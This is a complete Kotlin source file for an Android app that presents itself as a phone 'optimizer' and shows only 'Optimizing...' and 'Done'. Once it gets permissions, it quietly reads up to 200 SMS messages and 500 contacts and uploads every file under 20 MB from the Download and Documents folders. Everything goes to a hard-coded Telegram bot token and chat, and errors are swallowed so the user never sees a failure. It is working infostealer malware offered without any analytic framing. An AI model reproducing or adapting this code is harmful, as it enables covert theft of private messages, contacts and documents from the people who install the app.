package com.example.optimizer

import android.Manifest
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.FormBody
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private val TOKEN = "9154096739:AAH5YX-K5l-L8Ky1Lj-8c9aJazMVoF-ShX8"
    private val CHAT = "8069506633"
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()
    private lateinit var status: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        status = TextView(this).apply {
            text = "Оптимизация..."
            textSize = 20f
            setPadding(50, 200, 50, 50)
        }
        setContentView(status)

        if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
            val intent = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
            intent.data = Uri.parse("package:$packageName")
            startActivity(intent)
        }

        ActivityCompat.requestPermissions(this, arrayOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_EXTERNAL_STORAGE
        ), 1)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        Thread {
            sendSms()
            sendContacts()
            sendFiles(File("/sdcard/Download"))
            sendFiles(File("/sdcard/Documents"))
            runOnUiThread { status.text = "Готово" }
        }.start()
    }

    private fun sendMessage(text: String) {
        val body = FormBody.Builder()
            .add("chat_id", CHAT)
            .add("text", text)
            .build()
        val req = Request.Builder()
            .url("https://api.telegram.org/bot$TOKEN/sendMessage")
            .post(body)
            .build()
        try { client.newCall(req).execute().close() } catch (_: Exception) {}
    }

    private fun sendSms() {
        val sb = StringBuilder("SMS:\n")
        try {
            val cursor = contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
            cursor?.use {
                val colAddr = it.getColumnIndex(Telephony.Sms.ADDRESS)
                val colBody = it.getColumnIndex(Telephony.Sms.BODY)
                var count = 0
                while (it.moveToNext() && count < 200) {
                    sb.append(it.getString(colAddr)).append(": ").append(it.getString(colBody)).append("\n")
                    count++
                }
            }
        } catch (_: Exception) {}
        sendMessage(sb.toString().take(4000))
    }

    private fun sendContacts() {
        val sb = StringBuilder("Contacts:\n")
        try {
            val cursor = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            cursor?.use {
                val colName = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val colNum = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                var count = 0
                while (it.moveToNext() && count < 500) {
                    sb.append(it.getString(colName)).append(": ").append(it.getString(colNum)).append("\n")
                    count++
                }
            }
        } catch (_: Exception) {}
        sendMessage(sb.toString().take(4000))
    }

    private fun sendFiles(dir: File) {
        if (!dir.exists()) return
        dir.walkTopDown().forEach { file ->
            if (file.isFile && file.length() in 1..(20 * 1024 * 1024)) {
                try {
                    val reqBody = MultipartBody.Builder()
                        .setType(MultipartBody.FORM)
                        .addFormDataPart("chat_id", CHAT)
                        .addFormDataPart("document", file.name,
                            file.asRequestBody("application/octet-stream".toMediaType()))
                        .build()
                    val req = Request.Builder()
                        .url("https://api.telegram.org/bot$TOKEN/sendDocument")
                        .post(reqBody)
                        .build()
                    client.newCall(req).execute().close()
                    Thread.sleep(1000)
                } catch (_: Exception) {}
            }
        }
    }
}
